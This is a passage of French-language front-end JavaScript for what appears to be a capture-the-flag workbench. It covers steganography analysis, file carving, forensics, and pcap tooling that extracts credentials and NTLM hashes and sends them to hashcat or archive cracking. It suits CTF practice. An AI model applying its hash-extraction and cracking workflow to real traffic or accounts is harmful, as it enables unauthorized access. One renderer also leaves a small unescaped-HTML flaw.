function updateAudioRangeForMode() {
  const mode = $("#audio-reshape-mode").value;
  const range = $("#audio-reshape-value");
  if (mode === "pitch") { range.min = -48; range.max = 48; range.step = 1; range.value = 0; }
  else { range.min = 0.1; range.max = 4; range.step = 0.1; range.value = 1; }
  range.dispatchEvent(new Event("input"));
}
$("#audio-reshape-mode").addEventListener("change", updateAudioRangeForMode);
$("#audio-reshape-value").addEventListener("input", () => {
  const mode = $("#audio-reshape-mode").value;
  const v = parseFloat($("#audio-reshape-value").value);
  $("#audio-reshape-value-out").textContent = mode === "pitch" ? `${v > 0 ? "+" : ""}${v} demi-ton(s)` : `${v}×`;
});
updateAudioRangeForMode();
$("#btn-audio-reshape").addEventListener("click", () => {
  audioChain.push({ mode: $("#audio-reshape-mode").value, value: parseFloat($("#audio-reshape-value").value) });
  runAudioChain();
});

$("#btn-audio-bpm-detect").addEventListener("click", async () => {
  if (!audioWorkbenchRelpath) { alert("Choisis d'abord un fichier audio."); return; }
  if (!requireChallenge()) return;
  const base = `/api/stego/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}`;
  const label = $("#audio-bpm-detected");
  label.textContent = "Détection en cours…";
  try {
    const r = await API.post(`${base}/audio-bpm-detect`, null, { relpath: audioWorkbenchRelpath });
    label.textContent = r.verdict;
    if (r.bpm && !$("#audio-bpm-target").value) $("#audio-bpm-target").value = r.bpm;
  } catch (e) { label.textContent = "Erreur: " + e.message; }
});
$("#btn-audio-bpm-apply").addEventListener("click", () => {
  const target = parseFloat($("#audio-bpm-target").value);
  if (!target || target < 40 || target > 300) { alert("Donne un BPM cible entre 40 et 300."); return; }
  audioChain.push({ mode: "bpm", value: target });
  runAudioChain();
});

function renderBinwalkSignatures(sigs) {
  const el = $("#binwalk-signatures");
  if (!sigs || !sigs.length) { el.textContent = "Aucune signature supplémentaire détectée (fichier simple)."; return; }
  el.innerHTML = sigs.map((s, i) => {
    const end = (i + 1 < sigs.length) ? sigs[i + 1].offset : "";
    return `<div class="downloads-item"><label style="cursor:default">
      <span class="downloads-name">${s.offset_hex} — ${s.description}</span>
      <button type="button" class="btn-link carve-fill" data-start="${s.offset}" data-end="${end}">Découper depuis ici</button>
    </label></div>`;
  }).join("");
  el.querySelectorAll(".carve-fill").forEach(b => b.addEventListener("click", () => {
    $("#carve-start").value = b.dataset.start;
    $("#carve-end").value = b.dataset.end;
  }));
}

function combinedFileOptions() {
  const d = state.detail;
  if (!d) return [];
  const subdirs = [["files", d.files], ["scans", d.scans], ["loot", d.loot]];
  const opts = [];
  for (const [subdir, list] of subdirs) {
    for (const f of (list || [])) opts.push({ subdir, path: f.path });
  }
  return opts;
}

function fillDiffSelects() {
  const opts = combinedFileOptions();
  const html = opts.length
    ? opts.map(o => `<option value="${o.subdir}::${o.path}">${o.subdir}/${o.path}</option>`).join("")
    : `<option value="">(aucun fichier)</option>`;
  $("#diff-a").innerHTML = html;
  $("#diff-b").innerHTML = html;
}

$("#btn-carve").addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const relpath = selectedStegoFile();
  if (!relpath) { alert("Choisis un fichier dans la section Stegano ci-dessus."); return; }
  const start = parseInt($("#carve-start").value, 10);
  if (Number.isNaN(start)) { alert("Indique au moins un offset de début."); return; }
  const endRaw = $("#carve-end").value;
  const out = $("#carve-output");
  out.textContent = "…";
  try {
    const r = await API.post(
      `/api/stego/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/carve-offset`,
      { subdir: "files", start, end: endRaw ? parseInt(endRaw, 10) : null, save_as: $("#carve-name").value || null },
      { relpath }
    );
    out.textContent = formatResult(r);
    await refreshChallenge();
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

$("#btn-crack-archive").addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const relpath = selectedStegoFile();
  if (!relpath) { alert("Choisis un fichier (zip/rar/7z) dans la section Stegano ci-dessus."); return; }
  const out = $("#stego-output");
  $("#stego-gallery").innerHTML = "";
  out.textContent = "en cours…";
  revealStegoResult("Cracker une archive");
  try {
    const r = await API.post(
      `/api/crypto/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/crack-archive`,
      null, { relpath }
    );
    out.textContent = formatResult(r);
    revealStegoResult("Cracker une archive", true);
  } catch (e) { out.textContent = "Erreur : " + e.message; revealStegoResult("Cracker une archive", false); }
});

$("#btn-diff").addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const [aSubdir, aPath] = $("#diff-a").value.split("::");
  const [bSubdir, bPath] = $("#diff-b").value.split("::");
  if (!aPath || !bPath) { alert("Choisis deux fichiers à comparer."); return; }
  const out = $("#diff-output");
  const gallery = $("#diff-gallery");
  out.textContent = "…"; gallery.innerHTML = "";
  try {
    const r = await API.post(
      `/api/stego/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}/diff`,
      { a_subdir: aSubdir, a_relpath: aPath, b_subdir: bSubdir, b_relpath: bPath }
    );
    out.textContent = formatResult(r);
    const imgs = [r.zoom_file, r.diff_file].filter(Boolean);
    showGallery(gallery, imgs, "img");
    await refreshChallenge();
  } catch (e) { out.textContent = "Erreur: " + e.message; }
});

function showGallery(el, paths, kind) {
  el.innerHTML = (paths || []).map(p => {
    const subdir = p.split("/")[0];
    const rel = p.split("/").slice(1).join("/");
    const url = fileUrl(subdir, rel);
    const media = kind === "audio"
      ? `<audio controls src="${url}"></audio>`
      : `<img src="${url}" loading="lazy" title="Cliquer pour agrandir">`;
    return `<figure>${media}<figcaption>${p.split("/").pop()}</figcaption></figure>`;
  }).join("");
  if (kind !== "audio") {
    el.querySelectorAll("img").forEach(img => img.addEventListener("click", () => openLightbox(img.src, img.alt)));
  }
}

// ── Visionneuse plein écran (images de galerie : spectrogramme, bitplanes, canaux...) ──
function openLightbox(url, alt) {
  $("#lightbox-img").src = url;
  $("#lightbox-img").alt = alt || "";
  $("#lightbox-overlay").style.display = "flex";
}
function closeLightbox() {
  $("#lightbox-overlay").style.display = "none";
  $("#lightbox-img").src = "";
}
$("#lightbox-overlay").addEventListener("click", (e) => { if (e.target.id !== "lightbox-img") closeLightbox(); });
$("#lightbox-close").addEventListener("click", closeLightbox);
window.addEventListener("keydown", (e) => {
  if (e.key === "Escape" && $("#lightbox-overlay").style.display !== "none") closeLightbox();
});

// ── STÉGANO : atelier image, extracteur de bits, analyses automatiques ──
// Dès qu'un fichier est choisi, tout ce qui peut tourner tout seul tourne
// (façon Aperisolve) : vues de l'image + analyses outil par outil, chacune
// avec son propre état. Le résultat est mis en cache par fichier : changer
// d'onglet ou relancer une action ne refait pas tout.
const FLAG_JS_RE = /[A-Za-z0-9_]{2,15}\{[^{}\s]{2,120}\}/;
const stegoCache = new Map();   // clé fichier -> { lab, auto: {id: state} }
const lab = { views: [], idx: 0, zoom: "fit", pixelCtx: null, pixelImg: null, key: "" };

function stegoKey(path) { return `${state.ctf}/${state.cat}/${state.chall}::${path}`; }
function stegoBase() { return `/api/stego/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}`; }
function relToUrl(p) { const sub = p.split("/")[0]; return fileUrl(sub, p.split("/").slice(1).join("/")); }
function toolMissing(name) {
  if (!toolsLast) return false;
  const t = toolsLast.tools.find(x => x.name === name);
  return t ? !t.ok : false;
}
function toolHint(name) {
  const t = toolsLast && toolsLast.tools.find(x => x.name === name);
  return t && t.install ? t.install : "";
}

// ── atelier image ──
async function loadLab(path) {
  const thumbs = $("#lab-thumbs");
  const key = stegoKey(path);
  lab.key = key;
  const cached = stegoCache.get(key)?.lab;
  if (!cached) thumbs.innerHTML = `<div class="muted lab-loading">${ic("loader-circle", "ic-spin")}Génération des vues (canaux, palettes, 32 plans de bits)…</div>`;
  let m = cached;
  try {
    if (!m) {
      m = await API.post(`${stegoBase()}/analyze-image`, null, { relpath: path });
      const c = stegoCache.get(key) || {};
      c.lab = m; stegoCache.set(key, c);
    }
  } catch (e) {
    thumbs.innerHTML = `<div class="pp-err">${escapeHtml(e.message)}</div>`;
    return;
  }
  if (lab.key !== key) return;  // un autre fichier a été choisi entre-temps
  $("#lab-meta").textContent = `${m.width}×${m.height} px · mode ${m.mode}${m.alpha ? " · avec transparence" : ""}`;
  lab.views = m.groups.flatMap(g => g.views);
  thumbs.innerHTML = m.groups.map(g => `
    <div class="lab-group">
      <div class="lab-group-title">${escapeHtml(g.title)}</div>
      <div class="lab-grid">${g.views.map(v => {
        const i = lab.views.indexOf(v);
        return `<button type="button" class="lab-thumb" data-i="${i}" title="${escapeHtml(v.name)}">
          <img src="${relToUrl(v.path)}" loading="lazy" alt=""><span>${escapeHtml(v.name)}</span></button>`;
      }).join("")}</div>
    </div>`).join("");
  thumbs.querySelectorAll(".lab-thumb").forEach(b => b.addEventListener("click", () => showLabView(parseInt(b.dataset.i, 10))));
  // inspecteur de pixels : lit l'image d'origine (même origine -> lisible)
  lab.pixelCtx = null;
  const orig = new Image();
  orig.onload = () => {
    const c = document.createElement("canvas");
    c.width = orig.naturalWidth; c.height = orig.naturalHeight;
    const ctx = c.getContext("2d", { willReadFrequently: true });
    ctx.drawImage(orig, 0, 0);
    lab.pixelCtx = ctx;
  };
  orig.src = relToUrl(lab.views[0].path);
  showLabView(0);
}
function showLabView(i) {
  if (!lab.views.length) return;
  lab.idx = (i + lab.views.length) % lab.views.length;
  const v = lab.views[lab.idx];
  const url = relToUrl(v.path);
  $("#lab-img").src = url;
  $("#lab-img").style.display = "";
  $("#lab-empty").style.display = "none";
  $("#lab-view-name").textContent = `${v.name}  (${lab.idx + 1}/${lab.views.length})`;
  $("#lab-open").href = url;
  $("#lab-dl").href = url;
  $("#lab-dl").setAttribute("download", v.path.split("/").pop());
  $$("#lab-thumbs .lab-thumb").forEach(b => b.classList.toggle("on", parseInt(b.dataset.i, 10) === lab.idx));
  $(`#lab-thumbs .lab-thumb[data-i="${lab.idx}"]`)?.scrollIntoView({ block: "nearest" });
  applyLabZoom();
}
function applyLabZoom() {
  const img = $("#lab-img");
  img.classList.toggle("pixelated", lab.zoom !== "fit");
  if (lab.zoom === "fit") { img.style.width = ""; img.style.maxWidth = "100%"; img.style.maxHeight = "70vh"; }
  else {
    const z = parseInt(lab.zoom, 10);
    const setW = () => { img.style.width = (img.naturalWidth * z) + "px"; };
    img.style.maxWidth = "none"; img.style.maxHeight = "none";
    if (img.complete && img.naturalWidth) setW(); else img.onload = setW;
  }
  $$("#lab-zoom button").forEach(b => b.classList.toggle("on", b.dataset.zoom === String(lab.zoom)));
}
$("#lab-prev").addEventListener("click", () => showLabView(lab.idx - 1));
$("#lab-next").addEventListener("click", () => showLabView(lab.idx + 1));
$$("#lab-zoom button").forEach(b => b.addEventListener("click", () => { lab.zoom = b.dataset.zoom; applyLabZoom(); }));
window.addEventListener("keydown", (e) => {
  if (!$("#view-stego").classList.contains("active") || !lab.views.length) return;
  if (e.target.closest("input, textarea, select")) return;
  if (e.key === "ArrowRight") { e.preventDefault(); showLabView(lab.idx + 1); }
  if (e.key === "ArrowLeft") { e.preventDefault(); showLabView(lab.idx - 1); }
});
$("#lab-img").addEventListener("mousemove", (e) => {
  const img = e.currentTarget;
  if (!lab.pixelCtx || !img.naturalWidth) return;
  const rect = img.getBoundingClientRect();
  const x = Math.floor((e.clientX - rect.left) * img.naturalWidth / rect.width);
  const y = Math.floor((e.clientY - rect.top) * img.naturalHeight / rect.height);
  if (x < 0 || y < 0 || x >= img.naturalWidth || y >= img.naturalHeight) return;
  const [r, g, b, a] = lab.pixelCtx.getImageData(x, y, 1, 1).data;
  const bin = (v) => v.toString(2).padStart(8, "0");
  $("#lab-pixel").innerHTML =
    `<span class="px-swatch" style="background:rgba(${r},${g},${b},${a / 255})"></span>` +
    `<b>x ${x} · y ${y}</b> &nbsp; <span class="px-r">R ${r}</span> <span class="px-g">G ${g}</span> <span class="px-b">B ${b}</span> <span>A ${a}</span>` +
    ` &nbsp; <code>#${[r, g, b].map(v => v.toString(16).padStart(2, "0")).join("")}</code>` +
    ` &nbsp; <span class="muted">bits R ${bin(r)} · G ${bin(g)} · B ${bin(b)}</span>`;
});

// réglages en direct sur la vue affichée
function applyLiveFilter() {
  const f = `brightness(${$("#c-brightness").value}) contrast(${$("#c-contrast").value}) hue-rotate(${$("#c-hue").value}deg) saturate(${$("#c-saturate").value}) invert(${$("#c-invert").checked ? 1 : 0}) grayscale(${$("#c-grayscale").checked ? 1 : 0})`;
  $("#lab-img").style.filter = f;
}
["c-brightness", "c-contrast", "c-hue", "c-saturate", "c-invert", "c-grayscale"].forEach(id => $(`#${id}`).addEventListener("input", applyLiveFilter));
$("#btn-reset-color").addEventListener("click", () => {
  $("#c-brightness").value = 1; $("#c-contrast").value = 1; $("#c-hue").value = 0; $("#c-saturate").value = 1;
  $("#c-invert").checked = false; $("#c-grayscale").checked = false; $("#c-channel").value = "";
  applyLiveFilter();
});
function setColorPreviewSrc(relpath) { $("#color-preview").src = relpath ? fileUrl("files", relpath) : ""; }
$("#btn-save-color").addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const relpath = selectedStegoFile();
  if (!relpath) { showToast("Choisis un fichier.", 3000, "fail"); return; }
  const r = await API.post(`${stegoBase()}/colors`, {
    brightness: parseFloat($("#c-brightness").value), contrast: parseFloat($("#c-contrast").value),
    invert: $("#c-invert").checked, grayscale: $("#c-grayscale").checked,
    channel: $("#c-channel").value || null, save_as: `color_${Date.now()}.png`,
  }, { relpath });
  await refreshChallenge();
  showToast(`Sauvé : <b>${escapeHtml(r.saved)}</b>`, 3500, "ok");
});

// ── extracteur de bits ──
$("#bits-bits").innerHTML = [7, 6, 5, 4, 3, 2, 1, 0].map(b =>
  `<label class="inline-check bit-${b}"><input type="checkbox" value="${b}" ${b === 0 ? "checked" : ""}>${b}</label>`).join("");
const BITS_PRESETS = [
  ["LSB RGB", "RGB", [0], "row", "msb"], ["LSB BGR", "BGR", [0], "row", "msb"], ["LSB R", "R", [0], "row", "msb"],
  ["LSB G", "G", [0], "row", "msb"], ["LSB B", "B", [0], "row", "msb"], ["LSB RGBA", "RGBA", [0], "row", "msb"],
  ["LSB RGB (LSB d'abord)", "RGB", [0], "row", "lsb"], ["LSB RGB colonnes", "RGB", [0], "col", "msb"],
  ["2 bits RGB", "RGB", [1, 0], "row", "msb"], ["bit 1 RGB", "RGB", [1], "row", "msb"], ["MSB RGB", "RGB", [7], "row", "msb"],
];
$("#bits-presets").innerHTML = BITS_PRESETS.map((p, i) => `<button type="button" class="pwn-chip" data-i="${i}">${escapeHtml(p[0])}</button>`).join("");
$$("#bits-presets button").forEach(b => b.addEventListener("click", () => {
  const [, ch, bits, scan, order] = BITS_PRESETS[parseInt(b.dataset.i, 10)];
  $("#bits-channels").value = ch; $("#bits-scan").value = scan; $("#bits-order").value = order;
  $$("#bits-bits input").forEach(c => { c.checked = bits.includes(parseInt(c.value, 10)); });
  runBitsExtract(b);
}));
$("#btn-bits-extract").addEventListener("click", (e) => runBitsExtract(e.currentTarget));
async function runBitsExtract(btn) {
  if (!requireChallenge()) return;
  const relpath = selectedStegoFile();
  if (!relpath) return;
  const bits = $$("#bits-bits input").filter(c => c.checked).map(c => parseInt(c.value, 10));
  const box = $("#bits-result");
  box.innerHTML = `<span class="muted">${ic("loader-circle", "ic-spin")} extraction…</span>`;
  const r = await API.post(`${stegoBase()}/extract-bits`, {
    channels: $("#bits-channels").value || "RGB", bits: bits.length ? bits : [0],
    scan: $("#bits-scan").value, bit_order: $("#bits-order").value,
  }, { relpath });
  box.className = "bits-result " + (r.flag ? "found" : r.type ? "typed" : "");
  box.innerHTML = `
    <div class="bits-summary">${r.flag ? `${ic("flag", "ic-flag")}<b>Flag : <code>${escapeHtml(r.flag)}</code></b> ${flagWrapBtn(r.flag)} · ` : ""}${r.type ? `${ic("package")}fichier <b>${escapeHtml(r.type)}</b> reconnu · ` : ""}
      ${r.length} octets · ${Math.round(r.printable_ratio * 100)} % imprimables ·
      <a href="${relToUrl(r.saved)}" target="_blank">${escapeHtml(r.saved)}</a></div>
    <div class="muted">Début en texte :</div><pre class="output">${escapeHtml(r.text_head || "(rien de lisible au début)")}</pre>
    <div class="muted">Début en hex :</div><pre class="output">${escapeHtml(r.hex_head)}</pre>`;
  if (r.flag) showToast(`${ic("flag")}Flag dans les bits : <b>${escapeHtml(r.flag)}</b>`, 8000, "ok");
  refreshChallenge().catch(() => {});
}

// ── analyses automatiques ──
// id, titre, outil requis, pour quels types, appel, résumé du résultat
const STEGO_AUTO = [
  { id: "identify", title: "Identification (file, exiftool, binwalk, strings, QR)", types: ["image", "audio", "other"],
    run: (p) => API.post(`${stegoBase()}/identify`, null, { relpath: p }),
    summary: (r) => r.verdict || "",
    after: (r) => { renderBinwalkSignatures(r.binwalk_signatures); return [r.png_dimension_fix?.fixed_png, r.png_dimension_fix?.revealed_crop].filter(Boolean); } },
  { id: "zsteg", title: "zsteg (LSB automatique PNG/BMP)", tool: "zsteg", types: ["image"], when: (p) => /\.(png|bmp)$/i.test(p),
    run: (p) => API.post(`${stegoBase()}/zsteg`, null, { relpath: p }),
    summary: (r) => r.stdout ? `${r.stdout.trim().split("\n").length} ligne(s) -- les lignes « text: » sont les plus intéressantes` : "" },
  { id: "steghide", title: "steghide (sans mot de passe)", tool: "steghide", types: ["image", "audio"], when: (p) => /\.(jpe?g|bmp|wav|au)$/i.test(p),
    run: (p) => API.post(`${stegoBase()}/steghide-extract`, { passphrase: "" }, { relpath: p }),
    summary: (r) => r.ok ? "Données extraites sans mot de passe !" : "Rien sans mot de passe -- essaie stegseek (dictionnaire) dans « Autres actions »" },
  { id: "png-chunks", title: "Chunks PNG", types: ["image"], when: (p) => /\.png$/i.test(p),
    run: (p) => API.post(`${stegoBase()}/png-chunks`, null, { relpath: p }), summary: (r) => r.verdict || "" },
  { id: "jpeg-sof", title: "Dimensions JPEG (SOF)", types: ["image"], when: (p) => /\.jpe?g$/i.test(p),
    run: (p) => API.post(`${stegoBase()}/jpeg-sof-info`, null, { relpath: p }), summary: (r) => r.verdict || "" },
  { id: "lsb-quick", title: "LSB brut (aperçu)", types: ["image"],
    run: (p) => API.post(`${stegoBase()}/lsb-quick`, null, { relpath: p }), summary: (r) => r.verdict || "" },
  { id: "spectrogram", title: "Spectrogramme", tool: "ffmpeg", types: ["audio"],
    run: (p) => API.post(`${stegoBase()}/spectrogram`, null, { relpath: p }),
    summary: () => "Un message dessiné dans les fréquences se voit ici", after: (r) => [r.file].filter(Boolean) },
  { id: "wav-lsb", title: "LSB audio", types: ["audio"], when: (p) => /\.wav$/i.test(p),
    run: (p) => API.post(`${stegoBase()}/wav-lsb-extract`, null, { relpath: p }), summary: (r) => r.verdict || "" },
  { id: "pdf", title: "Scan PDF", types: ["other"], when: (p) => /\.pdf$/i.test(p),
    run: (p) => API.post(`${stegoBase()}/pdf-scan`, null, { relpath: p }), summary: (r) => r.verdict || "" },
  { id: "whitespace", title: "Espaces / tabulations (snow)", types: ["other"], when: (p) => /\.(txt|md|html?|csv)$/i.test(p),
    run: (p) => API.post(`${stegoBase()}/whitespace-decode`, null, { relpath: p }), summary: (r) => r.verdict || "" },
];
function autoCardHtml(a) {
  return `<div class="auto-card" id="auto-${a.id}" data-state="wait">
    <div class="auto-head"><span class="auto-badge"></span><span class="auto-title">${escapeHtml(a.title)}</span>
      <button type="button" class="btn-link auto-rerun" title="relancer" aria-label="relancer">${ic("rotate-cw")}</button></div>
    <div class="auto-summary muted">en cours…</div>
    <details class="auto-details"><summary>détails</summary><pre class="output auto-out"></pre></details>
    <div class="gallery auto-gallery"></div>
  </div>`;
}
function setAutoCard(a, st) {
  const card = $(`#auto-${a.id}`);
  if (!card) return;
  card.dataset.state = st.state;
  const badge = { ok: "check", flag: "flag", none: "minus", missing: "triangle-alert", error: "x" }[st.state];
  card.querySelector(".auto-badge").innerHTML = badge ? ic(badge) : "";
  card.querySelector(".auto-summary").innerHTML = st.html || "";
  card.querySelector(".auto-out").textContent = st.out || "";
  card.querySelector(".auto-details").style.display = st.out ? "" : "none";
  const gal = card.querySelector(".auto-gallery");
  showGallery(gal, st.images || [], "img");
}
async function runAutoOne(a, path, key) {
  if (a.tool && toolMissing(a.tool)) {
    const st = { state: "missing", html: `outil <b>${escapeHtml(a.tool)}</b> non installé${toolHint(a.tool) ? ` -- <code>${escapeHtml(toolHint(a.tool))}</code>` : ""}` };
    saveAuto(key, a.id, st); setAutoCard(a, st); return st;
  }
  setAutoCard(a, { state: "wait", html: "en cours…" });
  let st;
  try {
    const r = await a.run(path);
    const out = formatResult(r);
    const images = a.after ? a.after(r) : [];
    const missing = r && (r.tool_missing || (/outil absent/.test(r.error || "")));
    const flag = (r && r.flag_candidates && r.flag_candidates[0]) || (out.match(FLAG_JS_RE) || [])[0];
    if (missing) st = { state: "missing", html: `outil <b>${escapeHtml(r.tool_missing || a.tool || "?")}</b> non installé`, out };
    else if (flag) st = { state: "flag", html: `${ic("flag", "ic-flag")}<b><code>${escapeHtml(flag)}</code></b> ${flagWrapBtn(flag)} -- ${escapeHtml(a.summary(r) || "")}`, out, images };
    else {
      const sum = a.summary(r) || "";
      const empty = /rien d'évident|rien sans|pas de flag|que des chunks|rien d'anormal/i.test(sum) && !images.length;
      st = { state: empty ? "none" : "ok", html: escapeHtml(sum), out, images };
    }
  } catch (e) {
    const msg = e.message || String(e);
    st = /outil absent|échec ffmpeg: $/.test(msg)
      ? { state: "missing", html: `outil non installé (${escapeHtml(a.tool || "?")})` }
      : { state: "error", html: escapeHtml(msg) };
  }
  saveAuto(key, a.id, st);
  if (stegoKey(selectedStegoFile()) === key) setAutoCard(a, st);
  return st;
}
function saveAuto(key, id, st) {
  const c = stegoCache.get(key) || {};
  c.auto = c.auto || {}; c.auto[id] = st;
  stegoCache.set(key, c);
}
async function runStegoAuto(path, type, force) {
  const grid = $("#stego-auto-grid");
  if (!path || !state.chall) { grid.innerHTML = `<div class="muted">Choisis un fichier.</div>`; $("#stego-auto-summary").textContent = ""; return; }
  const key = stegoKey(path);
  if (force) stegoCache.delete(key);
  const list = STEGO_AUTO.filter(a => a.types.includes(type) && (!a.when || a.when(path)));
  grid.innerHTML = list.map(autoCardHtml).join("");
  list.forEach(a => $(`#auto-${a.id} .auto-rerun`).addEventListener("click", () => runAutoOne(a, path, key).then(updateAutoSummary)));
  const cached = stegoCache.get(key)?.auto || {};
  await Promise.all(list.map(a => cached[a.id] ? (setAutoCard(a, cached[a.id]), cached[a.id]) : runAutoOne(a, path, key)));
  updateAutoSummary();
  if (type === "image") loadLab(path);
}
function updateAutoSummary() {
  const cards = $$("#stego-auto-grid .auto-card");
  const n = (s) => cards.filter(c => c.dataset.state === s).length;
  const parts = [];
  if (n("flag")) parts.push(`${n("flag")} piste(s) de flag`);
  if (n("ok")) parts.push(`${n("ok")} résultat(s)`);
  if (n("none")) parts.push(`${n("none")} sans rien`);
  if (n("missing")) parts.push(`${n("missing")} outil(s) manquant(s)`);
  if (n("error")) parts.push(`${n("error")} erreur(s)`);
  if (n("wait")) parts.push(`${n("wait")} en cours`);
  $("#stego-auto-summary").textContent = parts.join(" · ");
}
$("#btn-stego-rerun").addEventListener("click", () => {
  const path = selectedStegoFile();
  if (path) runStegoAuto(path, currentStegoType(path), true);
});
function currentStegoType(path) {
  if (stegoSniffedType) return stegoSniffedType;
  if (STEGO_IMAGE_EXT.test(path)) return "image";
  if (STEGO_AUDIO_EXT.test(path)) return "audio";
  return "other";
}
$("#stego-result-close").addEventListener("click", () => { $("#stego-result").style.display = "none"; });
// le résultat d'une action apparaît juste sous les boutons, et on le montre
function revealStegoResult(title, ok) {
  const box = $("#stego-result");
  box.style.display = "";
  $("#stego-result-title").innerHTML = `${ok === undefined ? ic("loader-circle", "ic-spin") : ok ? ic("check", "ic-flag") : ic("x", "ic-fail")}${escapeHtml(title)}`;
  box.classList.remove("flash"); void box.offsetWidth; box.classList.add("flash");
  box.scrollIntoView({ behavior: "smooth", block: "nearest" });
}

// ── FORENSICS ────────────────────────────────────────────────────────
$$("[data-forensics]").forEach(btn => btn.addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const relpath = $("#forensics-file").value;
  if (!relpath) { alert("Choisis un fichier."); return; }
  const out = $("#forensics-output");
  out.textContent = "…";
  const base = `/api/forensics/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}`;
  try {
    let r;
    switch (btn.dataset.forensics) {
      case "binwalk": r = await API.post(`${base}/binwalk`, null, { relpath }); break;
      case "carve-foremost": r = await API.post(`${base}/carve`, null, { relpath, tool: "foremost" }); break;
      case "pcap-stats": r = await API.post(`${base}/pcap-stats`, null, { relpath }); break;
      case "extract-http": r = await API.post(`${base}/extract-http-objects`, null, { relpath }); break;
      case "volatility": r = await API.post(`${base}/volatility`, null, { relpath, plugin: $("#vol-plugin").value }); break;
      case "strings": r = await API.post(`${base}/strings`, null, { relpath }); break;
      case "hexdump": r = await API.post(`${base}/hexdump`, null, { relpath, offset: +($("#foren-hex-offset").value || 0), length: +($("#foren-hex-len").value || 512) }); break;
      case "entropy": r = await API.post(`${base}/entropy`, null, { relpath }); break;
    }
    out.textContent = typeof r === "string" ? r : formatResult(r);
    await refreshChallenge();
  } catch (e) { out.textContent = "Erreur: " + e.message; }
}));

// ── RÉSEAU (pcap) ──────────────────────────────────────────────────────
function networkBase() { return `/api/network/${enc(state.ctf)}/${enc(state.cat)}/${enc(state.chall)}`; }

async function followNetworkStream(relpath, index) {
  const out = $("#network-output");
  out.textContent = "…";
  try {
    out.textContent = formatResult(await API.post(`${networkBase()}/stream`, null, { relpath, index }));
  } catch (e) { out.textContent = "Erreur: " + e.message; }
}

$$("[data-network]").forEach(btn => btn.addEventListener("click", async () => {
  if (!requireChallenge()) return;
  const relpath = $("#network-file").value;
  if (!relpath) { alert("Choisis une capture."); return; }
  const out = $("#network-output");
  const streamsBox = $("#network-streams");
  const base = networkBase();
  try {
    if (btn.dataset.network === "streams") {
      out.textContent = "…";
      const r = await API.post(`${base}/streams`, null, { relpath });
      const flux = (r && r.flux) || [];
      if (!flux.length) { out.textContent = "Aucun flux TCP dans cette capture."; streamsBox.hidden = true; return; }
      $("#network-stream-list").innerHTML = flux.map(f => `
        <button type="button" class="tile" data-stream-index="${f.index}">
          <span class="tile-title">${escapeHtml(f.a)} ↔ ${escapeHtml(f.b)}</span>
          <span class="tile-sub">${f.paquets} paquet(s) · ${f.octets} octets de données</span>
        </button>`).join("");
      streamsBox.hidden = false;
      out.textContent = `${flux.length} flux TCP. Clique un flux pour le réassembler.`;
      return;
    }
    if (btn.dataset.network === "hashes") {
      out.textContent = "…";
      const r = await API.post(`${base}/hashes`, null, { relpath });
      renderNetworkHashes(r);
      out.textContent = r.verdict || "";
      return;
    }
    out.textContent = "…";
    const action = btn.dataset.network; // summary | creds
    out.textContent = formatResult(await API.post(`${base}/${action}`, null, { relpath }));
  } catch (e) { out.textContent = "Erreur: " + e.message; }
}));

// Rendu des hashes NTLM extraits d'une capture, avec bouton « Cracker ».
function renderNetworkHashes(r) {
  const box = $("#network-hashes");
  const list = $("#network-hashes-list");
  const verdict = $("#network-hashes-verdict");
  if (!box || !list) return;
  verdict.textContent = r.verdict || "";
  const rows = (r && r.hashes) || [];
  if (!rows.length) {
    list.innerHTML = '<p class="muted">Rien à afficher.</p>';
    box.hidden = false; return;
  }
  list.innerHTML = rows.map((h, i) => {
    const who = `${escapeHtml(h.user || "?")}${h.domain ? "@" + escapeHtml(h.domain) : ""}`;
    const badge = h.complete
      ? `<span class="hash-badge ok">${escapeHtml(h.type)} · -m ${h.mode}</span>`
      : `<span class="hash-badge warn">${escapeHtml(h.type)} · défi serveur manquant</span>`;
    return `<div class="hash-card">
      <div class="hash-head">${badge}<span class="hash-who">${who}</span>
        <span class="muted hash-where">${escapeHtml(h["où"] || "")}</span></div>
      <pre class="hash-line" data-line="${i}">${escapeHtml(h.hashcat)}</pre>
      <div class="hash-actions">
        <button type="button" class="btn-sm" data-copy="${i}">${ic("copy")}Copier</button>
        ${h.complete ? `<button type="button" class="btn-sm primary" data-crack="${i}">${ic("key-round")}Cracker avec hashcat</button>` : ""}
        <span class="hash-hint muted">flag : <code>RM{${escapeHtml(h.user || "user")}:MOTDEPASSE}</code></span>
      </div>
    </div>`;
  }).join("");
  list.querySelectorAll("[data-copy]").forEach(b => b.addEventListener("click", () => {
    const h = rows[+b.dataset.copy];
    navigator.clipboard?.writeText(h.hashcat).then(
      () => showToast("Ligne hashcat copiée.", 1800, "ok"),
      () => showToast("Copie impossible — sélectionne le texte à la main.", 3000, "fail"));
  }));
  list.querySelectorAll("[data-crack]").forEach(b => b.addEventListener("click", () => {
    const h = rows[+b.dataset.crack];
    sendHashToCracking(h.hashcat, h.mode);
  }));
  box.hidden = false;
}

// Rendu de l'analyse multi-protocoles (DNS/HTTP/mail/IRC/SNMP/TLS/Kerberos).
function renderNetworkProtocols(r) {
  const box = $("#network-protocols");
  const body = $("#network-protocols-body");
  const verdict = $("#network-protocols-verdict");
  if (!box || !body) return;
  box.hidden = false;
  verdict.innerHTML = (r.flags && r.flags.length
    ? `${ic("flag", "ic-flag")}<b>Flag : <code>${escapeHtml(r.flags[0])}</code></b> ${flagWrapBtn(r.flags[0])} · ` : "")
    + escapeHtml(r.verdict || "");

  const esc = escapeHtml;
  const sections = [];
  const sec = (title, inner) => sections.push(
    `<details class="proto-sec" open><summary>${esc(title)}</summary><div class="proto-in">${inner}</div></details>`);
  const table = (head, rows) =>
    `<table class="proto-table"><thead><tr>${head.map(h => `<th>${esc(h)}</th>`).join("")}</tr></thead>`
    + `<tbody>${rows.map(tr => `<tr>${tr.map(c => `<td>${c}</td>`).join("")}</tr>`).join("")}</tbody></table>`;
  const code = s => `<code>${esc(s)}</code>`;

